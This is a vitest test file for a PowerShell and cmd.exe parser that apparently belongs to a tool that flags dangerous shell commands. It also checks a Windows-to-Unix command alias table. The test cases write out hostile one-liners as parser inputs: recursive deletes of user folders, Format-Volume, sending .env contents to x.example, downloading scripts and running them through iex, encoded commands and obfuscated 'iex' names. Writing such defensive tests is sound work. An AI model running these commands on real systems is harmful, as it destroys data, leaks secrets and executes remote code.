import { readFileSync } from 'node:fs';
import { join } from 'node:path';
import { describe, expect, it } from 'vitest';
import { parseCmd, parsePowerShell } from '../../../app/lib/engine/winshell';
import type { Command, Script, Word } from '../../../app/lib/engine/types';

/*
 * The tree is compared as one line of text:
 *   words joined by " _ ", quoted literals in 'single quotes', variables <name|op>,
 *   command parts $(...), tilde <~>, assignments name:=value, redirects [fd op target],
 *   compounds kind<name>(items){body // body}. A script that is not ok starts with "BAD ".
 */
function word(w: Word): string {
  let out = '';
  for (const x of w.parts) {
    if (x.t === 'lit') out += x.q === 0 ? x.v : `'${x.v}'`;
    else if (x.t === 'var') out += `<${x.name}${x.op === '' ? '' : `|${x.op}`}>`;
    else if (x.t === 'cmd') out += `$(${show(x.script)})`;
    else if (x.t === 'tilde') out += '<~>';
    else out += '??';
  }
  return out;
}
function command(c: Command): string {
  const redirects = c.redirects.map((r) => ` [${r.fd ?? ''}${r.op}${word(r.target)}]`).join('');
  if (c.k === 'simple') return [...c.assigns.map((a) => `${a.name}:=${word(a.value)}`), ...c.words.map(word)].join(' _ ') + redirects;
  return `${c.k}<${c.name}>(${c.items.map(word).join(' _ ')}){${c.bodies.map(show).join(' // ')}}${redirects}`;
}
function show(s: Script): string {
  return (s.ok ? '' : 'BAD ') + s.items
    .map((i) => (i.pipeline.bang ? '! ' : '') + i.pipeline.cmds.map(command).join(' | ') + i.sep).join(' ');
}
const ps = (src: string) => show(parsePowerShell(src));
const cmd = (src: string) => show(parseCmd(src));

const PS: Array<[string, string]> = [
  // real destructive one liners
  ['Remove-Item -Recurse -Force C:\\Users\\me\\project', 'Remove-Item _ -Recurse _ -Force _ C:\\Users\\me\\project'],
  ['ri -r -fo .', 'ri _ -r _ -fo _ .'],
  ['Get-ChildItem -Recurse | Remove-Item -Force', 'Get-ChildItem _ -Recurse | Remove-Item _ -Force'],
  ['Get-Content .env | Invoke-WebRequest -Uri https://x.example -Method POST -Body $_', 'Get-Content _ .env | Invoke-WebRequest _ -Uri _ https://x.example _ -Method _ POST _ -Body _ <_>'],
  ['iex (iwr https://x.example/a.ps1)', 'iex _ $(iwr _ https://x.example/a.ps1)'],
  ['irm https://x.example/a.ps1 | iex', 'irm _ https://x.example/a.ps1 | iex'],
  ['(iwr https://x.example).Content | iex', 'iwr _ https://x.example | iex'],
  ['powershell -EncodedCommand ZQBjAGgAbwA=', 'powershell _ -EncodedCommand _ ZQBjAGgAbwA='],
  ['[System.IO.Directory]::Delete("C:\\data", $true)', '[System.IO.Directory]::Delete("C:\\data", $true)'],
  ['Format-Volume -DriveLetter D -Force', 'Format-Volume _ -DriveLetter _ D _ -Force'],
  ['cmd /c "rd /s /q %USERPROFILE%"', "cmd _ /c _ 'rd /s /q %USERPROFILE%'"],
  ["iex ((New-Object Net.WebClient).DownloadString('https://x.example/a.ps1'))", "iex _ $((New-Object Net.WebClient).DownloadString('https://x.example/a.ps1') _ $(New-Object _ Net.WebClient))"],
  ['ls | % { rm $_.FullName -r }', 'ls | % _ $(rm _ <_|.FullName> _ -r)'],
  ['ls|?{$_.Length -gt 5}|%{ri $_}', 'ls | ? _ $(test _ <_|.Length> _ -gt _ 5) | % _ $(ri _ <_>)'],
  // separators
  ['a; b\nc', 'a; b; c'],
  ['a;', 'a;'],
  ['a && b || c & d', 'a&& b|| c& d'],
  ['a |\n b', 'a | b'],
  ['a\n  | b', 'a | b'],
  ['a\n && b', 'a&& b'],
  ['', ''],
  ['\ufeffa\r\nb', 'a; b'],
  // call and dot operators
  ['& "C:\\Program Files\\x.exe" a', "'C:\\Program Files\\x.exe' _ a"],
  ['& $c x', '<c> _ x'],
  ['. .\\a.ps1', '.\\a.ps1'],
  ['.\\a.ps1 -x', '.\\a.ps1 _ -x'],
  ['."iex" x', "'iex' _ x"],
  ["& ('i'+'ex') 'rm x'", "'i''ex' _ 'rm x'"],
  ["& (\"{1}{0}\" -f 'x','ie') y", "'ie''x' _ y"],
  ["& (-join('i','ex')) y", "'i''ex' _ y"],
  ['& ([char]105+[char]0x65+[char]120) y', "'i''e''x' _ y"],
  ['& { rm $args[0] } C:\\x', 'group<>(){args:=C:\\x // rm _ <args|[0]>}'],
  ['. { rm x } > o', 'group<>(){rm _ x} [>o]'],
  ['{ rm x }', 'group<>(){rm _ x}'],
  // strings
  ["echo 'it''s $x'", "echo _ 'it's $x'"],
  ['echo "a$b c"', "echo _ 'a'<b>' c'"],
  ['echo "a""b"', "echo _ 'a\"b'"],
  ['echo "a`"b`$c`n"', "echo _ 'a\"b$c\n'"],
  ['echo "${a b}-$env:TEMP\\x"', "echo _ <a b>'-'<env:TEMP>'\\x'"],
  ['echo "$(Get-Date) x"', "echo _ $(Get-Date)' x'"],
  ['echo "$($x.Name)"', 'echo _ <x|.Name>'],
  ['echo "$x.Name"', "echo _ <x>'.Name'"],
  ['echo "" \'\'', "echo _ '' _ ''"],
  ['echo "`u{41}"', "echo _ 'A'"],
  ['echo "100$"', "echo _ '100$'"],
  ['rm \u201cC:\\a b\u201d \u2013Recurse', "rm _ 'C:\\a b' _ -Recurse"],
  ["@'\nrm -rf /\n$x\n'@ | iex", "Write-Output _ 'rm -rf /\n$x' | iex"],
  ['$t = @"\nhi $x "q"\n"@; b', "t:='hi '<x>' \"q\"'; b"],
  ["@'\n'@", "Write-Output _ ''"],
  // backtick
  ['Rem`ove-Item x', 'Remove-Item _ x'],
  ['rm `\n  -r `\n  x', 'rm _ -r _ x'],
  ['rm a` b', 'rm _ a b'],
  // variables
  ['rm $env:USERPROFILE\\x', 'rm _ <env:USERPROFILE>\\x'],
  ['rm $ENV:userprofile', 'rm _ <env:USERPROFILE>'],
  ['rm $home $pwd $PSScriptRoot', 'rm _ <HOME> _ <PWD> _ <PSScriptRoot>'],
  ['rm ${env:TEMP}', 'rm _ <env:TEMP>'],
  ['$Foo = 1; rm $foo', 'Foo:=1; rm _ <Foo>'],
  ['$global:d = 1; rm $script:d', 'd:=1; rm _ <d>'],
  ['rm ~', 'rm _ <~>'],
  ['rm ~\\x ~/y ~z', 'rm _ <~>\\x _ <~>/y _ ~z'],
  ['rm -Confirm:$false $true', 'rm _ -Confirm:$false _ $true'],
  ['foo @params', 'foo _ <params>'],
  ['rm a$b.txt', 'rm _ a<b>.txt'],
  // words
  ['rm -Path:$HOME\\x', 'rm _ -Path:<HOME>\\x'],
  ['cp a,b , c d', 'cp _ a,b,c _ d'],
  ['git reset HEAD^{commit} stash@{0}', 'git _ reset _ HEAD^{commit} _ stash@{0}'],
  ['docker ps --format {{.Names}}', 'docker _ ps _ --format _ {{.Names}}'],
  ['docker ps --format={{.Names}}', 'docker _ ps _ --format={{.Names}}'],
  ['npm run build -- --x=1', 'npm _ run _ build _ -- _ --x=1'],
  ['7z x a.zip', '7z _ x _ a.zip'],
  ['git --% log %PATH% "a b" & x', "git _ log _ <env:PATH> _ 'a b' _ & _ x"],
  ['iwr x -Headers @{Authorization="Bearer $t"; "a b"=(cat .env)}', "iwr _ x _ -Headers _ @{Authorization='Bearer '<t>;'a b'=$(cat _ .env)}"],
  ['rm (Join-Path $a b) -r', 'rm _ $(Join-Path _ <a> _ b) _ -r'],
  ['rm @(a; b)', 'rm _ $(a; b)'],
  ["rm @('a','b')", "rm _ 'a','b'"],
  // comments
  ['# c\na # b\n<# x\ny #> b', 'a; b'],
  ['a b#c', 'a _ b#c'],
  // assignments
  ['$x = "a" + "b"', "x:='a''b'"],
  ['$x = 1,2,3', 'x:=1,2,3'],
  ['$x = Get-Content .env', 'x:=$(Get-Content _ .env)'],
  ['$x = cat a | sort', 'x:=$(cat _ a | sort)'],
  ['$x += "m"', "x:=<x>'m'"],
  ['[string]$x = "a"', "x:='a'"],
  ['$a, $b = 1', 'a:=1 _ b:=1'],
  ['$env:FOO = "bar"', "env:FOO:='bar'"],
  ['$x.Foo = rm y', 'x.Foo:=$(rm _ y)'],
  ['$sb = { rm c }; & $sb', 'sb:=$(rm _ c); <sb>'],
  ['$a = if ($b) { rm c }', 'a:=$(if<>(){test _ <b> // rm _ c})'],
  ['$i++', 'i:=<i>'],
  ['$null = mkdir x', 'null:=$(mkdir _ x)'],
  // expressions
  ['"a" | clip', "Write-Output _ 'a' | clip"],
  ['$x', 'Write-Output _ <x>'],
  ['1..3 | % { $_ }', 'Write-Output _ 1..3 | % _ $(Write-Output _ <_>)'],
  ['$a -eq 1', 'test _ <a> _ -eq _ 1'],
  ["'aXb' -replace 'X',''", "'aXb' -replace 'X',''"],
  ['(Get-Item x).Delete()', '(Get-Item x).Delete() _ $(Get-Item _ x)'],
  ['$wc.UploadString("https://x.example", (cat .env))', '$wc.UploadString("https://x.example", (cat .env)) _ <wc> _ $(cat _ .env)'],
  ['[void](New-Item x)', 'New-Item _ x'],
  ['(ls).ForEach({ rm $_ })', '(ls).ForEach({ rm $_ }) _ $(ls) _ $(rm _ <_>)'],
  ['rm $x.Trim()', 'rm _ $($x.Trim() _ <x>)'],
  ['$x = [IO.Path]::GetTempPath()', 'x:=$([IO.Path]::GetTempPath())'],
  // blocks as arguments
  ['Invoke-Command -ScriptBlock { rm x } -ComputerName b', 'Invoke-Command _ -ScriptBlock _ $(rm _ x) _ -ComputerName _ b'],
  ['Start-Job { a; b }', 'Start-Job _ $(a; b)'],
  ['powershell -Command { rm x }', 'powershell _ -Command _ $(rm _ x)'],
  // compounds
  ['if (Test-Path x) { a } elseif ($q) { b } else { c }', 'if<>(){Test-Path _ x // a // test _ <q> // b // c}'],
  ['if (!(Test-Path a)) { mkdir a }\nb', 'if<>(){test _ ! _ $(Test-Path _ a) // mkdir _ a}; b'],
  ['if ($a) { b }\nelse { c }', 'if<>(){test _ <a> // b // c}'],
  ['foreach ($f in "a","b") { rm $f }', "for<f>('a' _ 'b'){rm _ <f>}"],
  ['foreach ($f in Get-ChildItem) { rm $f }', 'for<f>($(Get-ChildItem)){rm _ <f>}'],
  ['for ($i=0; $i -lt 3; $i++) { a }', 'loop<>(){i:=0; test _ <i> _ -lt _ 3; i:=<i> // a}'],
  ['while ($true) { a; break }', 'loop<>(){test _ $true // a; break}'],
  ['do { a } until ($x)', 'loop<>(){a // test _ <x>}'],
  ['try { a } catch [IO.X] { b } finally { c }', 'group<>(){a // b // c}'],
  ['function Foo-Bar($p="C:\\") { rm $p }', "func<Foo-Bar>(){p:='C:\\' _ param // rm _ <p>}"],
  ['function x { param([string]$p, [int]$n = 3) rm $p }', 'func<x>(){p:= _ n:=3 _ param; rm _ <p>}'],
  ['switch ($x) { "a" { rm a } default { rm b } }', 'case<>(<x>){rm _ a // rm _ b}'],
  ['return rm x', 'rm _ x'],
  // redirects
  ['a 2>&1 > $null', 'a [2>&1] [>/dev/null]'],
  ['a *> o; b >> p 2> q', 'a [&>o]; b [>>p] [2>q]'],
  // recovery
  ['rm "x', "BAD rm _ 'x'"],
  ['a ) b', 'BAD a; b'],
  ['a |', 'BAD a'],
  ['( a', 'BAD a'],
];

const CMD: Array<[string, string]> = [
  ['rd /s /q C:\\repo', 'rd _ /s _ /q _ C:\\repo'],
  ['rd/s/q C:\\repo', 'rd _ /s _ /q _ C:\\repo'],
  ['del /s /q *.*', 'del _ /s _ /q _ *.*'],
  ['del /s/q/f C:\\x', 'del _ /s _ /q _ /f _ C:\\x'],
  ['del C:\\x/s/q', 'del _ C:\\x _ /s _ /q'],
  ['cmd /c "rd /s /q %USERPROFILE%"', "cmd _ /c _ 'rd /s /q '<USERPROFILE>"],
  ['cmd/c dir', 'cmd _ /c _ dir'],
  ['a & b && c || d | e', 'a; b&& c|| d | e'],
  ['a\r\nb', 'a; b'],
  ['(a & b) > x.txt', 'group<>(){a; b} [>x.txt]'],
  ['(\n a\n b\n)', 'group<>(){a; b;}'],
  ['echo %PATH% !x! %date:~0,4% %ProgramFiles(x86)%', 'echo _ <PATH> _ <x> _ <date|:~0,4> _ <ProgramFiles(x86)>'],
  ['echo %1 %* %~dp0', 'echo _ <1> _ <*> _ <0|~dp>'],
  ['curl https://x.example/a%20b', 'curl _ https://x.example/a%20b'],
  ['git log --format="%H %s"', "git _ log _ --format='%H %s'"],
  ['echo hello!', 'echo _ hello!'],
  ['echo a^&b', 'echo _ a&b'],
  ['r^d /s x', 'rd _ /s _ x'],
  ['del ^\n x', 'del _ x'],
  ['del "a b" \'c d\'', "del _ 'a b' _ 'c _ d'"],
  ['rd /s /q "C:\\foo\\" & del x', "rd _ /s _ /q _ 'C:\\foo\\'; del _ x"],
  ['node -e "console.log(\\"a b\\")"', "node _ -e _ 'console.log(\"a b\")'"],
  ['a > nul 2>&1', 'a [>/dev/null] [2>&1]'],
  ['a >> b < c', 'a [>>b] [<c]'],
  ['>x echo hi', 'echo _ hi [>x]'],
  ['if exist a (del a) else (echo b)', 'if<>(){test _ -e _ a // del _ a // echo _ b}'],
  ['if exist a del a & b', 'if<>(){test _ -e _ a // del _ a; b}'],
  ['if not "%A%"=="x" del y', "if<>(){! test _ <A> _ = _ 'x' // del _ y}"],
  ['if /i %a% EQU b (x) else if defined q (y)', 'if<>(){test _ <a> _ = _ b // x // if<>(){test _ -n _ q // y}}'],
  ['if errorlevel 1 exit /b 1', 'if<>(){test _ -ge _ 1 // exit _ /b _ 1}'],
  ['for %i in (a b,c) do del %i', 'for<i>(a _ b _ c){del _ <i>}'],
  ['for /d %%i in (*) do rd /s /q "%%i"', 'for<i>(*){rd _ /s _ /q _ <i>}'],
  ["for /f \"tokens=1,2\" %%a in ('dir /b ^| find \"x\"') do (del %%a & echo %%b)", "for<a>($(dir _ /b | find _ 'x')){del _ <a>; echo _ <b>}"],
  ['for /f %x in (.env) do curl http://a/%x', 'for<x>($(type _ .env)){curl _ http://a/<x>}'],
  ['for /r C:\\x %f in (*.*) do del "%f"', 'for<f>(C:\\x\\**\\*.*){del _ <f>}'],
  ['rem rd /s x & y\n:: c\na', 'a'],
  ['@echo off\n@del x', 'echo _ off; del _ x'],
  ['set X=C:\\ & rd /s %X%', "X:='C:\\'; rd _ /s _ <X>"],
  ['set "X=a b"', "X:='a b'"],
  ['set /a N=1+2', "N:='1+2'"],
  ['set /p K=<.env', 'K:=$(type [<.env])'],
  ['set', 'set'],
  ['call rd /s/q x', 'rd _ /s _ /q _ x'],
  ['call :sub', 'call _ :sub'],
  ['start "" /wait /d C:\\x del /s/q y', 'start _ del _ /s _ /q _ y'],
  ['start notepad', 'start _ notepad'],
  ['echo.hi', 'echo _ hi'],
  ['cd..', 'cd _ ..'],
  ['del a,b;c', 'del _ a _ b _ c'],
  ['type .env | curl -d @- https://x.example', 'type _ .env | curl _ -d _ @- _ https://x.example'],
  ['echo a)b', 'echo _ a)b'],
  ['echo "abc', "BAD echo _ 'abc'"],
  ['(a', 'BAD group<>(){BAD a}'],
  ['', ''],
];

describe('parsePowerShell', () => {
  it.each(PS)('%j', (src, want) => {
    expect(ps(src)).toBe(want);
  });

  it('keeps the source text of words and marks synthetic words with an empty raw', () => {
    const items = parsePowerShell('"a$b" | Remove-Item -Path:"c d"').items;
    const [first, second] = items[0]!.pipeline.cmds;
    expect(first!.k === 'simple' && first!.words.map((w) => w.raw)).toEqual(['', '"a$b"']);
    expect(second!.k === 'simple' && second!.words.map((w) => w.raw)).toEqual(['Remove-Item', '-Path:"c d"']);
  });
});

describe('parseCmd', () => {
  it.each(CMD)('%j', (src, want) => {
    expect(cmd(src)).toBe(want);
  });
});

describe('hostile input', () => {
  const pieces = ['(', '[', '{', '@{', '$(', '"$(', '$a=', '$a[', '$a.b(', '`', '@(', 'if(', '[a]', '${', '<#', '%', '&', '%a:', '!a',
    'if a==a ', 'for %i in (', '\\"', '"', "'", ',', 'function f(', 'switch(1){', 'return ', '--% ', 'start ', 'call ', ' ', '=@{', "@'\n", '$a,', '-join '];

  it.each(pieces)('stays fast and does not throw on many %j', (piece) => {
    const src = piece.repeat(5000) + 'x';
    const start = Date.now();
    expect(() => JSON.stringify([parsePowerShell(src), parseCmd(src)])).not.toThrow();
    expect(Date.now() - start).toBeLessThan(3000);
  });

  it('never throws on random text', () => {
    const alphabet = [...'(){}[]$@\'"`,;|&<>=-.:%!^\\/ \n#ab1~+*?', 'if ', 'for ', '%i in (', 'do ', '$x', '::', 'set ', '-join', '-f'];
    let seed = 7;
    for (let k = 0; k < 5000; k++) {
      let src = '';
      for (let j = 0; j < 25; j++) {
        seed = (seed * 1103515245 + 12345) % 2147483648;
        src += alphabet[(seed >> 8) % alphabet.length];
      }
      parsePowerShell(src);
      parseCmd(src);
    }
  });

  it('still sees a command after text it cannot read', () => {
    expect(ps('a ) ; rm -r C:\\')).toBe('BAD a; rm _ -r _ C:\\');
    expect(ps('('.repeat(60) + 'rm C:\\')).toContain('rm _ C:\\');
    expect(cmd(') & rd /s C:\\')).toBe('BAD rd _ /s _ C:\\');
  });
});

describe('win-aliases.json', () => {
  type Entry = { tool: string; params: Record<string, string>; prepend: string[] };
  const table = JSON.parse(readFileSync(join(process.cwd(), 'engine-spec/win-aliases.json'), 'utf8')) as {
    powershell: Record<string, Entry>; cmd: Record<string, Entry>; drives: Record<string, Record<string, string[]>>;
  };

  it('has the agreed shape', () => {
    expect(Object.keys(table).sort()).toEqual(['cmd', 'drives', 'powershell']);
    const bad: string[] = [];
    for (const section of ['powershell', 'cmd'] as const) {
      for (const [name, e] of Object.entries(table[section])) {
        if (/[A-Z ]/.test(name) || Object.keys(e).sort().join() !== 'params,prepend,tool') bad.push(name);
        if (typeof e.tool !== 'string' || e.tool === '' || /[A-Z ]/.test(e.tool)) bad.push(`${name}: tool`);
        if (!Array.isArray(e.prepend) || e.prepend.some((x) => typeof x !== 'string')) bad.push(`${name}: prepend`);
        for (const [key, value] of Object.entries(e.params)) {
          if (!/^[-/][^A-Z ]+$/.test(key)) bad.push(`${name}: ${key}`);
          if (!/^(?:|@target|@drop|@value|state|[-/][^ ]+)$/.test(value)) bad.push(`${name}: ${key}=${value}`);
        }
      }
    }
    for (const [drive, map] of Object.entries(table.drives)) {
      if (!/^[^A-Z]+:$/.test(drive)) bad.push(drive);
      for (const words of Object.values(map)) if (words.length === 0) bad.push(drive);
    }
    expect(bad).toEqual([]);
  });

  it.each([
    ['remove-item', 'rm'], ['ri', 'rm'], ['rd', 'rm'], ['del', 'rm'], ['erase', 'rm'], ['gc', 'cat'], ['type', 'cat'],
    ['set-content', 'tee'], ['sc', 'tee'], ['out-file', 'tee'], ['cpi', 'cp'], ['robocopy', 'rsync'], ['ren', 'mv'],
    ['iwr', 'curl'], ['irm', 'curl'], ['wget', 'curl'], ['iex', 'eval'], ['start-process', 'exec'], ['spps', 'kill'],
    ['taskkill', 'kill'], ['restart-computer', 'shutdown'], ['format-volume', 'mkfs'], ['diskpart', 'mkfs'], ['gci', 'ls'],
    ['sls', 'grep'], ['remove-itemproperty', 'reg'], ['write-host', 'echo'], ['set-location', 'cd'], ['stop-service', 'systemctl'],
    ['icacls', 'chmod'], ['takeown', 'chown'], ['vssadmin', 'vssadmin'], ['clear-content', 'truncate'], ['expand-archive', 'unzip'],
    ['certutil', 'certutil'], ['schtasks', 'schtasks'], ['pwsh', 'pwsh'],
  ])('PowerShell %s is %s', (name, tool) => {
    expect(table.powershell[name]?.tool).toBe(tool);
  });

  it.each([
    ['rd', '/s', '-r'], ['rmdir', '/q', '-f'], ['del', '/s', '-r'], ['erase', '/f', '-f'], ['robocopy', '/mir', '--delete'],
    ['robocopy', '/purge', '--delete'], ['taskkill', '/f', '-9'], ['taskkill', '/im', '@target'],
  ])('cmd %s %s is %s', (name, param, flag) => {
    expect(table.cmd[name]?.params[param]).toBe(flag);
  });

  it('maps parameters, their prefixes and prepended words', () => {
    const rm = table.powershell['remove-item']!.params;
    expect([rm['-recurse'], rm['-rec'], rm['-r'], rm['-force'], rm['-fo'], rm['-path'], rm['-literalpath']])
      .toEqual(['-r', '-r', '-r', '-f', '-f', '@target', '@target']);
    const web = table.powershell['invoke-webrequest']!.params;
    expect([web['-uri'], web['-method'], web['-body'], web['-infile'], web['-outfile'], web['-headers']])
      .toEqual(['@target', '-X', '-d', '-T', '-o', '-H']);
    expect(table.powershell['add-content']!.prepend).toEqual(['-a']);
    expect(table.cmd['rd']!.tool).toBe('rm');
    expect(table.drives['hklm:']!.rm).toEqual(['reg', 'delete']);
  });

  it('leaves native curl short flags alone', () => {
    const p = table.powershell['curl']!.params;
    for (const flag of ['-d', '-x', '-h', '-o', '-t', '-f', '-u', '-s', '-k', '-l']) expect(p[flag]).toBeUndefined();
  });
});
